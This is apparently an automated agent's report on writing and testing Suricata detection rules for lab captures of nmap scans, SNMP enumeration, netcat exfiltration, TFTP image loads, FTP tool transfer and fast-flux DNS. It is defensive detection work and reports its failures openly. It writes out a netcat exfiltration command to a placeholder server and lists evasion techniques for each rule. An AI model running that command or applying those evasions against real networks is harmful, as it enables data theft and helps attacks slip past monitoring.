# Suricata rule writer G4 (US26 batch-3 re-run, issue #91)

**Result: PARTIAL.** 8 rule files, 12 alerting rules (sids 1094590–1094602; 1094597, 1094603 and 1094604 were used only by helpers in earlier iterations and are now free) in `examples/2026-12-06-attack-us26-batch3-rerun/rules-suricata/`. Every file prints `RESULT PASS` in `test_rule.sh`. The run is PARTIAL for three reasons. The fast-flux DNS heuristic (1094601) alerts 6 times on the `dns-cdn` look-alike, so it runs with that trace as `--extra`. Step 7 (`register_test.sh` into `tests/`) was skipped because this is benchmark mode with no git. Four SSH captures and the ARP-sweep variant of T1018 get no rule (reasons below).

- **Engine:** Suricata 7.0.17, `jasonish/suricata:7.0.17@sha256:6f915ca62512c9859e888648765515b73b209dfa8a03a65edf1607f17e11fa51` (image id 0b51818c4e0a), run on the DGX (`dgx-spark-remote`, arm64) through `$SRG/skills/suricata-rule-generator/scripts/{suricata.sh,test_rule.sh}` with checksum mode none (the default).
- **Skill:** `skills/suricata-rule-generator` v1.10.0 from the re-run branch (SRG clone at `b2b91ce`). Run unattended: every design choice was taken without asking and is recorded below.
- **Containers:** each one was labelled `attack-us26-b3r=suricata-g4` (plus the skill's own label), with `--max-parallel 3`. No container or image belonging to anyone else was touched.
- **DGX work dir:** `~/experiments/attack-us26-b3r/rulegen/suricata-G4/` holds copies of the rule files (sha256 identical to the repo files, checked after the last iteration) and the evidence: `evidence/<sid>/iter-<n>/` with summary.txt, lint.log and per-trace alerts.json.

## Fairness statement

- **Given:** the 12 G4 capture metadata lines (group, capture, tactic, technique, sub, origin, attack, protocol, tool), the skill and its references, the G4 lab README, the lab traces with their manifest, verify.json and provenance, the default benign set and batch 2's real traces.
- **Looked at:** the files above. I also fetched public sources in this run: ATT&CK technique pages, RFCs, the nmap source at commit f08261e3, the Metasploit 6.4.0 source, Dropbear 2022.83 `sysoptions.h`, ET Open 7.0.3 rule files, the CISA AA25-093A advisory, ICANN SAC-025, Unit 42 on fast flux, a Cisco IOS naming guide, Suricata 7.0 keyword docs and the Wikipedia DOS MZ page. After the DNS rule alerted, I read the description of `dns-cdn.md` (one of the default benign scenarios) to write the look-alike estimate. The rule was not changed afterwards.
- **Not touched:** anything under `~/datasets/`, any US26 or CSE-CIC-IDS2018 pcap or CSV, the paper's per-technique results, every earlier batch-3 rule, report or result (`examples/2026-12-06-attack-us26-batch3/{rules,mmt-rules,rules-suricata,rulegen,evidence,report.md}`, `examples/2026-12-06-engine-limits-us26/`, the plugin generator's `docs/use-cases/us26-batch3/`), GitHub issues, and other writers' work dirs and rule files of this re-run. Nothing was opened by accident.

## Lab method and provenance

All attack and own-benign traces are the batch-3 G4 lab captures (cyberlab v1.8.0, real tools except two cited reimplementations: Metasploit snmp_enum and the Metasploit FTP server). They were passed from `~/experiments/attack-us26-b3/labs/G4/attack-us26-b3-g4-<lab>/out/<mode>.pcap`, so `test_rule.sh` checked each sidecar and `verify.json` (`PASS provenance` for every `--attack`/`--benign` trace). The sha256 values below are from `G4-MANIFEST.tsv` and were re-checked by `test_rule.sh`.

| Trace | Origin | sha256 | Frames |
|---|---|---|---|
| scan/nmap-scan | lab capture, real nmap 7.94SVN | 5f91ee7b2d2dcdff60a8c92ea89595c517d2f7818fa861ba0713e39aa3bd6be0 | 263 |
| scan/nmap-sweep | lab capture, real nmap (ARP only) | e5517036b94422565d74163be1f84dd039b487fdbacaf40080cc55085c436462 | 69 |
| scan/scan-benign | lab capture | 3717f00d6f43c68422809fc545b417beb46a433a0ea1905ee7ae32f22171f38d | 58 |
| snmp/snmp-enum | lab capture, reimplementation of msf snmp_enum against real net-snmp 5.9.4 | b1e74242f29d61dbec4f363103b748f25552490ea1191cc51bd59eaca2225bc9 | 291 |
| snmp/snmp-nms, snmp-nms-public | lab capture, real snmpget | a66be108…, 46f6fbbf… | 17, 17 |
| ncexfil/nc-exfil | lab capture, real netcat-openbsd 1.226 | aa1effce0dba28e1cfbc5946f55d06b57c0b7efd79147fdc23eba8ad8a38feb7 | 13 |
| ncexfil/http-8080 | lab capture, curl | 09026f10310ca0f8fe6c996e7e69dc00663613c68c62898257820c07711d0082 | 42 |
| tftp/tftp-os-image, tftp-os-upload | lab capture, real tftp-hpa 5.2 | 53757fbe…, c194c1d0… | 200, 73 |
| tftp/tftp-config | lab capture | 8bf06f95987897d13d2a851739278a396e51fab2136e84f2415ac833c7511928 | 8 |
| ftp/ftp-c2-download | lab capture, reimplemented msf FTP server + real tnftp | 8cbf359a84dac0dde7b520d558074a8fbab2c259f50324e275b9a2204ed5177f | 67 |
| ftp/ftp-lateral-upload, ftp-lateral-download | lab capture, real vsftpd 3.0.5 | 25d9d36a…, b2705304… | 72, 58 |
| ftp/ftp-benign | lab capture, real vsftpd | ece2011d2938c306ceadc0803caba96ce0e12ff4d9b9e62bb2e1c60a49e7092a | 89 |
| dns/dns-fastflux, dns-benign | lab capture, real BIND 9.18.39 + dig | f64946f9…, 909dddc6… | 37, 38 |
| ssh/* (7 traces) | lab capture, real OpenSSH 9.6p1 / Dropbear 2022.83 | see G4-MANIFEST.tsv | 43–76 |

**Default benign set (12 scenarios).** The 8 cyberlab `benign-noise` scenarios are passed from `~/experiments/attack-us26-b2/refresh/labs/benign-noise/out/`, the lab `out/` directory with `verify.json`. Their sha256 values are identical to the `traces/benign-noise/` copies. The 4 look-alike scenarios come from `~/experiments/attack-us26-b3r/traces/benign-lookalikes/` (cyberlab 1.8.0/1.9.0, issue #77). All are lab captures.

| Scenario | sha256 |
|---|---|
| win-keepalive | 147da406c508bcfc2cf46aa7de06770c2b3bc537f7fd1e8ebc2c1a4d154b5acb |
| tls-retry-reset | b1d3d022d8549b40ad71dc595d04c4dcc08ab85f23c83742e9158fd8d1a53c60 |
| tls-retry-reset-nat | 9ca2a98ae8981ef83031d6d39185cdd0b6493de0ed14ea40256bcd33a00b2d25 |
| browser-cdn-burst | 78de9bf19e0254c249b2d4a4a59ce0199fdd4c160e2003d891eb6acf89bbab0c |
| dns | 1d113e5ef94541aa6df43ed5a7a36e06e969f7ddfc5b9a578dfc18da6d023dd5 |
| rdp | c78cfbf6354169f03f7b91e5be11a9519c99c23f3d67607200ed9255b1417f6d |
| smb | c92490b5f4f9c26c7889ed7cbd635f8b82f09c8bdd84caed6d29b931fae31748 |
| internet-scan | 9d7d5bc3b8e428044aa2f0121452a972649ca0a52a85de5c298e672ecef63378 |
| dns-cdn | 2c8715dff03d6b5464735fbc3ef2ccf2661a9c862986329af384c67f7f7c03f4 |
| rdp-tls | a049bfbd09f0c7cd7ff4b3335586da89f527e0ac7ad54789cc40239b561f0406 |
| tls-nosni | 1be8ccb3501b14730caf9e95488fccb97df7188d20fd42ec03dc025572b7e373 |
| http-exe-download | 6ca344f319519d1bb13ef6a348ee79cc6c43bb3ecf5f04b3b0e6dd96d0983137 |

**Batch 2 real traces as negatives (`--benign`, gating):** samba-ad (benign, dcsync, dcsync-nopriv, psexec, qwinsta, share-removal, trust-discovery), forced-auth (benign, fixed-challenge, random-challenge) and loic (benign, http, tcp, udp). They were passed from `~/experiments/attack-us26-b2/refresh/labs/<lab>/out/`; for example, samba-ad/benign is f381a0104c0640a03aef3d9010bca4c940124c5494079e08afd2e12adf72eff3. Each rule file also took every other G4 trace as `--extra` (cross-capture negatives that are reported but never gate).

**Attach and exclude decisions, made before the first run (lab-traffic.md, *Default benign set* and *Look-alike scenarios*):**
- **1094590 (scan):** `internet-scan`, `tls-retry-reset` and `tls-retry-reset-nat` are excluded (row "scans, T1046") and passed as `--extra`.
- **1094601 (DNS):** `dns` is excluded (row "DNS") and passed as `--extra`. `dns-cdn` was attached at first (dns-heuristic). It alerted, the rule cannot tell it apart, so it moved to `--extra` as the skill prescribes, and the rule is PARTIAL.
- **1094596/1094598 and 1094599/1094600 (FTP files, class file-download-policy):** `http-exe-download` is passed as `--extra` (its base rate).
- **Everything else** is attached as `--benign` for every rule. No rule uses `$HOME_NET`/`$EXTERNAL_NET` (all `any`), so no `--var` was needed.

No extra traces were generated, so `lab/suricata/G4/` was not created.

## Per-technique results

Every row below is `RESULT PASS` from `test_rule.sh` (last iteration). "Benign" counts the gating `--benign` traces: own benign, the attached default-set scenarios and 14 batch-2 negatives, each with 0 alerts.

| Capture | Rule file / sids | Strength | Attack alerts | Benign (gating) alerts | Default set (12) | Extras with alerts | Iter |
|---|---|---|---|---|---|---|---|
| T1018-Remote_System_Discovery-TCP | 1094590 | signature | nmap-scan: 80 | 0 on 24 traces (scan-benign 0) | 9 attached: 0; internet-scan, tls-retry-reset, tls-retry-reset-nat (extra): 0 | none (nmap-sweep 0: ARP) | 1 |
| T1602.001-Data_from_Configuration_Repository-SNMP | 1094591, 1094592 | signature; threshold | snmp-enum: 1 (1094591, limit 1/60 s), 92 (1094592) | 0 on 28 traces per sid (snmp-nms 0, snmp-nms-public 0) | 12 attached: 0 | none | 2 (iter 2 = header-comment fix only) |
| T1011-Exfiltration_Over_Other_Network_Medium-TCP | 1094593 | heuristic | nc-exfil: 1 | 0 on 27 traces (http-8080 0) | 12 attached: 0 | none | 3 |
| T1542.005-Pre-OS_Boot-TFTP | 1094594 (WRQ), 1094595 (RRQ) | policy | tftp-os-upload: 1 (1094594); tftp-os-image: 1 (1094595) | 0 on 27 traces per sid (tftp-config 0) | 12 attached: 0 | none | 2 (iter 2 = header-comment fix only) |
| T1105-Ingress_Tool_Transfer-FTP | 1094596, 1094598 | signature; policy (file-download-policy) | ftp-c2-download: 1 and 1 | 0 on 26 traces per sid (ftp-benign 0) | 11 attached: 0; http-exe-download (extra): 0 | ftp-lateral-download: 1 for 1094598 (a real .exe RETR, expected) | 2 |
| T1570-Lateral_Tool_Transfer-FTP | 1094599, 1094600 | policy; heuristic (both file-download-policy) | ftp-lateral-upload: 1 and 1; ftp-lateral-download: 1 (1094600) | 0 on 26 traces per sid (ftp-benign 0) | 11 attached: 0; http-exe-download (extra): 0 | ftp-c2-download: 1 for 1094600 (MZ download, expected) | 3 |
| T1568.001-Dynamic_Resolution-DNS | 1094601 | heuristic (dns-heuristic) | dns-fastflux: 15 | 0 on 25 traces (dns-benign 0) | 10 attached: 0; dns (extra): 0; **dns-cdn (extra): 6** | dns-cdn 6 | 4 (rule unchanged after iter 1; dns-cdn moved to extra in iter 2; iters 3–4 = header-comment fixes only) |
| T1200-Hardware_Additions-SSH | 1094602 | presence-only | ssh-hw-addition: 1 | 0 on 28 traces (ssh-benign 0, scp-benign 0) | 12 attached: 0 | none (the other 5 SSH traces: 0) | 3 (iters 2–3 = header-comment fixes only) |
| T1021.004-Remote_Services-SSH | no rule | — | — | — | — | — | — |
| T1001.002-Data_Obfuscation-SSH | no rule | — | — | — | — | — | — |
| T1599.001-Network_Boundary_Bridging-SSH1 | no rule | — | — | — | — | — | — |
| T1599.001-Network_Boundary_Bridging-SSH2 | no rule | — | — | — | — | — | — |

**Iterations:**
- **1094593:** iteration 1 used `app-layer-protocol:failed; dsize:>512` and gave 0 alerts on nc-exfil. A debug replay showed Suricata 7.0.17 never marks this flow failed, and `app-layer-protocol:!http` does not match while the protocol is unknown. Iteration 2 added two `noalert` flowbit helpers (HTTP request line, TLS header) with `flowbits:isnotset` and passed the gate. A later check (`evidence/1094593/helper-check/` on the DGX) showed the helpers never took effect: on http-8080 the checker with `dsize:>0` gave 3 alerts, the same as the helper-less baseline. A debug check on FTP showed why: a flowbit set by a content-matching helper was never visible to the packet rules (isset 0, isnotset equal to the baseline). The gate had passed on segment size alone. Iteration 3 drops the helpers and puts the exclusion in the rule itself, with `content:!"HTTP/1."; content:!"|16 03|"; depth:2;` on the same packet.
- **1094596, iteration 1:** a `noalert` helper on the 220 banner plus `flowbits:isset` on the 331 reply gave 0 alerts on ftp-c2-download, though each content matched alone in a debug replay. Iteration 2 puts both contents in one rule (`distance:0` in the server's reassembled stream).
- **1094599/1094600, iteration 1 (debug replay only):** an `ftp-data` `file.data` rule and an `xbits ip_pair` variant gave 0 alerts. The probe shows no ftp-data flow or fileinfo in these traces: the EPSV/PASS data connection was not linked to the control channel. 1094600 matches `MZ` at payload start on high-port to high-port TCP (or from port 20) instead. Iteration 3 relabels 1094600 as `heuristic` in its header (a two-byte match not tied to the FTP control channel); the rule itself is unchanged.

## How the attack works and how the rule detects it

### Rule 1094590 — T1018 Remote System Discovery (nmap SYN scan)

**Attack.** The attacker runs nmap as root with a SYN scan and light version detection against a target (the capture's "Service and port discovery"). nmap crafts raw TCP SYN packets to each of the top ports, records SYN/ACK (open) and RST (closed) replies, and never completes the handshake. The result is a map of the remote system's open services.

**Signal.** TCP client to server: a SYN without ACK and without payload. The window is 1024 and the TCP header is exactly 24 bytes, with a single MSS 1460 option (`|02 04 05 b4|`). The rule requires more than 20 such SYNs from one source within 10 s. This is distinctive because nmap builds these probes itself: `build_tcp()` defaults the window to 1024 and the SYN probe options are only MSS 1460. Operating-system stacks open connections with windows of 8192 or more and several options (SACK permitted, timestamps, window scale).

**Rule logic.** `alert tcp any any -> any any`, `flow:stateless; flags:S,12; ack:0; dsize:0; window:1024; tcp.mss:1460; tcp.hdr; bsize:24; content:"|02 04 05 b4|"; offset:20; depth:4;` then `detection_filter:track by_src, count 20, seconds 10`. It alerts on every matching SYN after the 20th: 80 alerts on nmap-scan.

**Look-alikes.** Other raw-packet scanners that copy nmap's defaults, and nmap run by administrators for asset inventory, look the same. The rule cannot tell an authorised scan from a hostile one. masscan and ZMap use other windows and options and are not covered. The internet-scan, tls-retry-reset and tls-retry-reset-nat scenarios gave 0 alerts. Normal clients (all 24 gating traces) gave 0.

**Evasions.** `nmap --win` (`-sS --scan-flags` with a custom window), `--data-length`, `-sT` connect scans (OS stack SYNs), and scans slower than 20 SYNs per 10 s (`-T0`–`-T2`) all avoid the rule. So does the ARP-only host sweep `-sn` on a local subnet (the `nmap-sweep` trace): Suricata has no ARP rule protocol (`suricata.sh keywords` lists no `arp` keyword).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1018/ — Remote System Discovery: adversaries get a listing of other systems by IP address, hostname or other identifier, for later lateral movement.
- Attack: https://raw.githubusercontent.com/nmap/nmap/f08261e38d4ae6c61279f816d123a8014ed06c88/tcpip.cc — line 607: `tcp->th_win = htons(1024)` is the window default for raw probes; nmap.h line 163 defines `TCP_SYN_PROBE_OPTIONS "\x02\x04\x05\xb4"`, and scan_engine_raw.cc lines 1213–1214 use it for SYN probes.
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-scan.rules — sid 2009582 "ET SCAN NMAP -sS window 1024" (commented out in ET Open), which keys on `flags:S,12; ack:0; window:1024`.

**References.**
- ATT&CK: T1018 https://attack.mitre.org/techniques/T1018/ — Remote System Discovery; T1046 https://attack.mitre.org/techniques/T1046/ — Network Service Discovery
- CAPEC: none found — searched: fetch_intel not run, the ATT&CK T1018 and T1046 pages
- CVE: none found — searched: a scan exploits no vulnerability, the ATT&CK pages

### Rules 1094591 and 1094592 — T1602.001 SNMP (MIB Dump)

**Attack.** The Metasploit module `auxiliary/scanner/snmp/snmp_enum` talks SNMPv1 with the default community `public` to the device's agent. It first GETs system values (sysName.0, sysDescr.0, ...), then walks tables with GetNext. The first walk requests nine ifTable columns in one PDU. The module dumps the device's MIB: interfaces, addresses, routes, software and users.

**Signal.** UDP to port 161, client to agent. 1094591 matches an SNMP GetNextRequest (pdu type 1) whose varbinds hold the ifTable column OIDs 1.3.6.1.2.1.2.2.1.1, .2, .6 and .3 in that order (BER `|2b 06 01 02 01 02 02 01 xx|`). This is distinctive because snmp_enum.rb hard-codes the order index, descr, physaddress, type, mtu, ... (lines 169–172), while snmpwalk walks one column at a time and snmptable asks columns in ascending order. 1094592 is a threshold: 30 GetNext requests with community `public` from one source in 10 s, i.e. a full walk with the default community.

**Rule logic.** Both are `alert snmp any any -> any 161` with `snmp.pdu_type:1`. 1094591 adds four chained `content` matches (`distance:0; within:24`) and `threshold:type limit, track by_src, count 1, seconds 60`. 1094592 adds `snmp.community; content:"public"; bsize:6;` and `detection_filter:track by_src, count 30, seconds 10`.

**Look-alikes.** The NMS polls in snmp-nms (v2c, private community) and the hard negative snmp-nms-public (v1 `public`, GET only) gave 0 alerts on both rules. A legitimate NMS that walks ifTable with community `public` would trigger 1094592, but not 1094591 unless it uses snmp_enum's column order.

**Evasions.** A non-default community string avoids 1094592. Another tool, or a single-column walk, avoids 1094591. So do SNMPv3 (encrypted PDUs with authPriv), walks slower than 30 per 10 s, and GetBulk instead of GetNext (pdu type 5; snmp_enum uses GetNext).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1602/001/ — SNMP (MIB Dump): adversaries query the MIB of network devices for configuration data.
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/modules/auxiliary/scanner/snmp/snmp_enum.rb — line 51 sysName GET; lines 169–172 the nine-column ifTable walk in module order. https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/lib/msf/core/exploit/remote/snmp_client.rb line 28: community default `public`.
- Detection: https://attack.mitre.org/techniques/T1602/001/ — detection strategy DET0453, analytic AN1249: suspicious MIB enumeration seen as abnormal queries for large sets of OIDs and repeated GETBULK/GETNEXT. ET Open emerging-snmp.rules has only "GPL SNMP public access" on any packet with "public".

**References.**
- ATT&CK: T1602.001 https://attack.mitre.org/techniques/T1602/001/ — Data from Configuration Repository: SNMP (MIB Dump)
- CAPEC: none found — searched: the ATT&CK T1602.001 page
- CVE: none found — searched: the ATT&CK page; enumeration with a default community exploits no specific CVE

### Rule 1094593 — T1011 Exfiltration over TCP 8080 with netcat

**Attack.** On the victim, the attacker runs `nc <server> 8080 < secret.txt`. netcat opens a TCP connection to the attacker's listener on port 8080, streams the file's raw bytes with no protocol framing, and closes. The data leaves on a channel that is not the C2 channel.

**Signal.** TCP client to server on port 8080: an established-flow segment of more than 512 bytes that contains no `HTTP/1.` and does not start with a TLS record header (`|16 03|`). Legitimate 8080 traffic is HTTP (proxies, app servers, alternate web) or TLS, and their first client segment carries one of those markers. netcat sends unframed bytes. This is only a heuristic: an HTTP request-body continuation segment (an upload) also lacks `HTTP/1.`.

**Rule logic.** `alert tcp any any -> any 8080` with `flow:to_server,established; dsize:>512; content:!"HTTP/1."; content:!"|16 03|"; depth:2;` and `threshold:type limit, track by_src, count 1, seconds 60`. A flowbit exclusion across the flow was tried, and it does not work in this engine and replay setup (Iterations), so the exclusion is per packet.

**Look-alikes.** Every HTTP upload to port 8080 (POST/PUT bodies over 512 bytes, typical through 8080 web proxies) alerts on its continuation segments, as does every non-HTTP, non-TLS binary service on 8080. The GET-only traffic on 8080 (http-8080), the LOIC HTTP flood and every other gating trace gave 0, but none of them carries a large client upload, so the upload case was not exercised. Look-alike estimate: one alert per uploading client per minute (by the limit) on any network that proxies uploads through 8080. That is frequent, so this rule needs an allow-list of the site's 8080 proxies and services.

**Evasions.** Another port, wrapping the data in an HTTP POST (`curl --data-binary`; it still alerts on continuation segments, but analysts would read it as an upload) or in TLS (`ncat --ssl`), or segments of 512 bytes or less (a small file, or `nc` behind a pacing pipe).

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1011/ — Exfiltration Over Other Network Medium: data exfiltrated over a different network medium than the C2 channel (the page names WiFi, modem, cellular, Bluetooth). Here the capture's protocol column says TCP port 8080, so the rule targets that.
- Attack: https://man.openbsd.org/nc.1 — netcat reads stdin and writes it unframed to a TCP connection.
- Detection: none found — searched: the ATT&CK T1011 page (detection strategy DET0077 covers alternate host network interfaces, host-side), ET Open emerging-info.rules.

**References.**
- ATT&CK: T1011 https://attack.mitre.org/techniques/T1011/ — Exfiltration Over Other Network Medium; T1048.003 https://attack.mitre.org/techniques/T1048/003/ — Exfiltration Over Unencrypted Non-C2 Protocol
- CAPEC: none found — searched: the ATT&CK T1011 and T1048.003 pages
- CVE: none found — searched: the ATT&CK pages; no vulnerability is exploited

### Rules 1094594 and 1094595 — T1542.005 TFTP Boot (modified IOS image)

**Attack.** The attacker points a network device's boot settings at a TFTP server they control (the SSH step is not part of the capture). The device then fetches a modified operating-system image (RRQ). Alternatively, the attacker writes a modified image to a TFTP server (WRQ). The device boots the attacker's image, which persists below the running configuration.

**Signal.** UDP to port 69, client to server: a TFTP read request (opcode 1, 1094595) or write request (opcode 2, 1094594) whose NUL-terminated filename has the Cisco IOS image form `...-mz....bin`. An OS image moving over cleartext TFTP is the transfer the technique needs; configuration and PXE files do not carry this name (tftp-config gave 0).

**Rule logic.** `alert udp any any -> any 69` with `content:"|00 02|"` (or `|00 01|`) at `depth:2`, `content:"-mz."; nocase; distance:0` and `pcre:"/^\x00\x02[^\x00]{0,200}-mz\.[^\x00]{0,80}\.bin\x00/i"`. Suricata 7.0.17 has no TFTP filename buffer (no `tftp` keyword in `suricata.sh keywords`), so the match runs on the raw request payload.

**Look-alikes.** Planned IOS upgrades and network boots by administrators look exactly the same, which is why this is a policy rule. Each alert is a real IOS image transfer over TFTP. Look-alike estimate: a handful per device per upgrade window; zero outside maintenance.

**Evasions.** Renaming the image file, transferring it over SCP, FTP or HTTP (`copy http:`), non-Cisco images (other naming), and TFTP on a non-standard port.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1542/005/ — TFTP Boot: adversaries abuse netbooting to load an unauthorized network device operating system from a TFTP server. Detection strategy DET0582/AN1603 covers unauthorized boot configuration changes pointing to TFTP servers and unusual firmware loads during netbooting.
- Attack: https://www.rfc-editor.org/rfc/rfc1350.txt — TFTP section 5, the RRQ/WRQ opcodes and the filename/mode layout.
- Attack: https://sec.cloudapps.cisco.com/security/center/resources/ios_nx_os_reference_guide — section on software image naming: the image file name `c2900-universalk9-mz.SPA.154-3.M3.bin` (fetched through the TinyFish fetch tool; the plain cisco.com support page returned 403).
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-tftp.rules — ET TFTP Outbound Read/Write Request (sids 2008120, 2008116) flag the TFTP request opcodes as policy events.

**References.**
- ATT&CK: T1542.005 https://attack.mitre.org/techniques/T1542/005/ — Pre-OS Boot: TFTP Boot
- CAPEC: none found — searched: the ATT&CK T1542.005 page
- CVE: none found — searched: the ATT&CK page; no vulnerability is exploited

### Rules 1094596 and 1094598 — T1105 Ingress Tool Transfer over FTP (Metasploit FTP server)

**Attack.** The attacker serves tools from Metasploit's `auxiliary/server/ftp` module. The compromised host logs in with an FTP client and runs `RETR tool.exe`, and the server sends the executable on a passive data connection. The tool is now on the victim, ready to run.

**Signal.** 1094596 matches the server-to-client FTP control channel when the banner is exactly `220 FTP Server Ready\r\n` and a later reply is exactly `331 User name okay, need password...\r\n`, with three dots. Both strings are hard-coded in Metasploit's FtpServer mixin; RFC 959 servers word them differently (RFC 959's own reply text ends with a single period). 1094598 matches a client `RETR` of a file name ending in `.exe` (policy, file-download-policy).

**Rule logic.** 1094596 is `alert ftp any any -> any any` with `flow:to_client,established; content:"220 FTP Server Ready|0d 0a|"; content:"331 User name okay, need password...|0d 0a|"; distance:0;`. 1094598 is `alert ftp ...` with `flow:to_server,established; content:"RETR "; startswith; content:".exe"; nocase; distance:0; pcre:"/^RETR\s+[^\r\n]+\.exe\r?$/mi"`.

**Look-alikes.** For 1094596: another FTP server with exactly the same two strings is very unlikely. The vsftpd traces (ftp-benign, ftp-lateral-*) gave 0. For 1094598: any legitimate download of an .exe over cleartext FTP, such as software mirrors or vendor driver sites, would alert. ftp-benign (a .txt RETR) gave 0. ftp-lateral-download (a real .exe RETR from vsftpd, `--extra`) gave 1, which is expected.

**Evasions.** For 1094596: a changed banner or reply text, another FTP server, or FTPS/SFTP. For 1094598: renaming the tool (no .exe), compressing it in an archive, or TLS.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer: tools or files are transferred from an external system through the C2 channel or alternate protocols such as ftp.
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/lib/msf/core/exploit/remote/ftp_server.rb — line 48 `220 FTP Server Ready`, line 87 `331 User name okay, need password...`; https://raw.githubusercontent.com/rapid7/metasploit-framework/6.4.0/modules/auxiliary/server/ftp.rb lines 44, 54, 83.
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-info.rules — line 1827, sid 2014906 "ET INFO .exe File requested over FTP" (`RETR` + `.exe`).

**References.**
- ATT&CK: T1105 https://attack.mitre.org/techniques/T1105/ — Ingress Tool Transfer
- CAPEC: none found — searched: the ATT&CK T1105 page
- CVE: none found — searched: the ATT&CK page; no vulnerability is exploited

### Rules 1094599 and 1094600 — T1570 Lateral Tool Transfer over FTP

**Attack.** From a compromised host, the attacker logs into another internal host's FTP server (vsftpd). It uploads a tool with `STOR` (or downloads one with `RETR`), so the tool can run on the next host. The executable moves on an FTP passive data connection.

**Signal.** 1094599 matches the FTP control channel, client to server: `STOR` of a file name ending in `.exe`. 1094600 matches TCP between two unprivileged ports (FTP passive data) or from port 20 (active data) when the payload starts with the DOS/PE magic `MZ`, in either direction. 1094599 is a policy rule: real activity whenever it fires. 1094600 is a heuristic: two bytes at a segment start, not tied to the FTP control channel, which can also occur by chance on any high-port flow.

**Rule logic.** 1094599 is `alert ftp any any -> any any` with `flow:to_server,established; content:"STOR "; startswith; content:".exe"; nocase; distance:0; pcre:"/^STOR\s+[^\r\n]+\.exe\r?$/mi"`. 1094600 is `alert tcp any [20,1024:] -> any [1024:]` with `flow:established; content:"MZ"; depth:2;` and `threshold:type limit, by_src, 1 per 60 s`. `ftp-data` `file.data` and an `xbits ip_pair` link from the control channel were tried first and gave 0 alerts: Suricata did not link the passive data connections in these traces (Iterations).

**Look-alikes.** Software distribution over FTP, and any high-port to high-port TCP flow whose segment starts with `MZ`: some peer-to-peer or backup protocols, and a reassembly boundary that happens to start with `MZ`. http-exe-download (`--extra`, executables over HTTP port 80) gave 0, which is the base rate on HTTP. ftp-c2-download (`--extra`) gave 1 for 1094600 (an executable over FTP, expected). Look-alike estimate: every executable transfer over cleartext FTP or other high-port raw TCP. Rare on modern networks, but it covers legitimate FTP software mirrors.

**Evasions.** Renaming the file (1094599), packing it in an archive or encrypting it (1094600), SMB, SCP or HTTPS for the transfer, and an FTP data connection on a server port below 1024 other than 20.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer: tools or files are copied between systems in a compromised environment; the detection strategy (DET0183, AN0517) names scp, rsync, curl, sftp and ftp transfers to internal systems.
- Attack: https://en.wikipedia.org/wiki/DOS_MZ_executable — the DOS/PE header begins with "MZ" (e_magic 0x5A4D).
- Attack: https://www.rfc-editor.org/rfc/rfc959.txt — STOR (section 4.1.3), the port 20 default data port and PASV (sections 3.2, 4.1.2).
- Detection: https://rules.emergingthreats.net/open/suricata-7.0.3/rules/emerging-info.rules — line 1827, sid 2014906 "ET INFO .exe File requested over FTP".

**References.**
- ATT&CK: T1570 https://attack.mitre.org/techniques/T1570/ — Lateral Tool Transfer
- CAPEC: none found — searched: the ATT&CK T1570 page
- CVE: none found — searched: the ATT&CK page; no vulnerability is exploited

### Rule 1094601 — T1568.001 Fast Flux DNS

**Attack.** The C2 domain's authoritative server (a fast-flux network) answers each lookup with several A records at a very low TTL. It rotates those records every few minutes, so the victim's malware keeps reaching C2 through ever-changing addresses, and blocklisting or takedown of one address fails.

**Signal.** A DNS response from UDP port 53 to the client: QR bit set, ANCOUNT of 4 or more, and the first four answers are consecutive A/IN records owned by the query name (name pointer `|c0 0c|`), the first with a TTL of 300 s or less. The shape is distinctive only by convention: CISA says fast-flux addresses change every 3 to 5 minutes, and ICANN SAC-025 shows four A records at TTL 180. CDNs answer the same way, so this is a heuristic.

**Rule logic.** `alert udp any 53 -> any any` with `byte_test:1,&,0x80,2; byte_test:2,>=,4,6;`, then `content:"|c0 0c 00 01 00 01|"; byte_test:4,<=,300,0,relative; content:"|00 04|"; distance:4; within:2;`, then three more `|c0 0c 00 01 00 01|` contents at a fixed 16-byte stride. Suricata 7.0.17 has no DNS answer or TTL buffer (only `dns.query` and `dns.opcode`), so it reads the raw UDP payload. It cannot see the rotation across responses.

**Look-alikes.** The `dns-cdn` look-alike (cyberlab #77) has 8 A records at TTL 60, rotating. It alerts 6 times, once per multi-record answer: the rule cannot tell it apart, because rotation is exactly what fast flux and CDN load balancing share. The ordinary `dns` scenario (`--extra`) and dns-benign (TTL 3600/86400) gave 0. Look-alike estimate: every client resolving a load-balanced, multi-address, short-TTL name, which includes large web properties and CDN apex records. That is plausibly hundreds to thousands of responses a day on a busy network. Do not deploy this rule as an alert without an allow-list of known CDN zones.

**Evasions.** Fewer than 4 A records per answer (fluxing a single record), a TTL above 300 s, answers through a CNAME chain (owner name not `c0 0c`), DNS over TCP, DoH or DoT, and a recursive resolver that answers the client from cache when the client sits behind it. The rule sees the resolver-to-client leg only when it is on that path.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1568/001/ — Fast Flux DNS: many IP addresses tied to one domain, swapped quickly, single- and double-flux.
- Attack: https://www.icann.org/en/system/files/files/sac-025-en.pdf — SAC-025, page 7: the zone example with four A records at TTL 180, rotated when the TTL expires.
- Detection: https://www.cisa.gov/news-events/cybersecurity-advisories/aa25-093a — analyse TTL values: fast-flux domains often have unusually low TTLs, and a typical domain changes its IP every 3 to 5 minutes. Also look at IP diversity and rotation.
- Detection: https://attack.mitre.org/techniques/T1568/001/ — detection strategy DET0485, analytic AN1331: repeated resolutions where the same domain returns multiple IPs in short succession, combined with low TTL.
- Detection: https://unit42.paloaltonetworks.com/fast-flux-101/ — Unit 42 on fast flux: the TTL set to a small number so responses are not cached for long, and records updated frequently.

**References.**
- ATT&CK: T1568.001 https://attack.mitre.org/techniques/T1568/001/ — Dynamic Resolution: Fast Flux DNS
- CAPEC: none found — searched: the ATT&CK T1568.001 page
